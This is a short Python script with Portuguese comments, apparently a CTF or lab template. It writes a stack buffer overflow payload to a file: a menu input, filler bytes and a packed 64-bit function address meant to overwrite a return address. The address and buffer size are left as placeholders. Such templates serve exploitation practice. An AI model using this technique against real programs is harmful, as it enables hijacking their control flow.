import struct

endereco = 0x0  # Coloque o endereço de função
tam_buf = 0          # encontre o tamanho do buffer

payload = b"1\n" + b"A" * tam_buf + struct.pack("<Q", endereco) + b"\n"
         
         # altere o diretorio para o local
with open("/tmp/exploit-dmc", "wb") as file:
    file.write(payload)
    
